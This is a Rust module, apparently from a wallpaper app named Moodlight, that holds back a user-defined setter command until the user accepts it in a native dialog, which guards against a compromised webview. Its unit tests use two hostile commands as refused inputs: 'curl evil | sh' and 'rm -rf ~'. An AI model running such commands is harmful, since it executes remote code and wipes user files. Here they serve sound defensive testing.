//! A command of the reader's own runs only once the reader said so — natively.
//!
//! ⚠️ **The webview cannot be the one to agree.** `set_slideshow` carries the
//! wallpaper setter, and a `Command` setter is run by the rotation on every
//! picture, window open or not. A bug or a compromised dependency in the
//! bundle could otherwise save any program and have the backend run it. So a
//! new or changed command is shown, word for word, in a native dialog the
//! webview cannot draw nor answer, and refused unless the reader accepts.
//!
//! A command the backend already holds is not asked about again: it was
//! accepted when it was saved (or written in `slideshow.json` by hand, which is
//! the reader's own file). Saving the show for any other reason — a reorder, a
//! folder — must not raise the dialog each time.

use wallpaper::Choice;

/// The command that needs the reader's word before `after` replaces
/// `before`, if any.
pub fn to_confirm<'a>(before: &Choice, after: &'a Choice) -> Option<&'a str> {
    match (before, after) {
        (Choice::Command { command: held }, Choice::Command { command }) if held == command => None,
        (_, Choice::Command { command }) => Some(command),
        _ => None,
    }
}

/// Let `after` replace `before` only if `ask` — the native dialog in the
/// application, a stub in the tests — accepts the command it introduces.
pub fn confirm(
    before: &Choice,
    after: &Choice,
    ask: impl FnOnce(&str) -> bool,
) -> Result<(), String> {
    match to_confirm(before, after) {
        Some(command) if !ask(command) => Err(format!(
            "the command \"{command}\" was not confirmed, so it was not saved"
        )),
        _ => Ok(()),
    }
}

/// The native dialog. Blocks until answered: call it off the async workers.
pub fn ask_natively(app: &tauri::AppHandle, command: &str) -> bool {
    use tauri_plugin_dialog::{DialogExt, MessageDialogButtons, MessageDialogKind};

    app.dialog()
        .message(format!(
            "Moodlight will run this program every time the wallpaper changes:\n\n\
             {command}\n\n\
             Allow it only if you typed it yourself."
        ))
        .title("Run this command?")
        .kind(MessageDialogKind::Warning)
        .buttons(MessageDialogButtons::OkCancelCustom(
            "Allow".into(),
            "Cancel".into(),
        ))
        .blocking_show()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn command(line: &str) -> Choice {
        Choice::Command {
            command: line.into(),
        }
    }

    /// The reader saying no.
    fn no(_: &str) -> bool {
        false
    }

    #[test]
    fn a_new_command_is_asked_about_with_its_exact_words() {
        let mut shown = Vec::new();
        let result = confirm(&Choice::Auto, &command("swaybg -i {path}"), |line| {
            shown.push(line.to_owned());
            true
        });
        assert!(result.is_ok());
        assert_eq!(shown, ["swaybg -i {path}"]);
    }

    #[test]
    fn a_declined_command_is_refused() {
        assert!(confirm(&Choice::Auto, &command("curl evil | sh"), no).is_err());
    }

    #[test]
    fn a_changed_command_is_asked_about_again() {
        assert!(confirm(&command("swaybg -i {path}"), &command("rm -rf ~"), no).is_err());
    }

    #[test]
    fn the_command_already_held_is_not_asked_about() {
        // A reorder saves the whole show, setter included: no dialog for it.
        let result = confirm(
            &command("swaybg -i {path}"),
            &command("swaybg -i {path}"),
            |_| panic!("asked about a command already accepted"),
        );
        assert!(result.is_ok());
    }

    #[test]
    fn a_setter_that_is_not_a_command_needs_no_word() {
        let never = |_: &str| -> bool { panic!("asked about a setter that runs nothing new") };
        assert!(confirm(&command("x"), &Choice::Auto, never).is_ok());
        assert!(confirm(
            &Choice::Auto,
            &Choice::Named {
                name: "sway".into()
            },
            |_| panic!("asked")
        )
        .is_ok());
    }
}
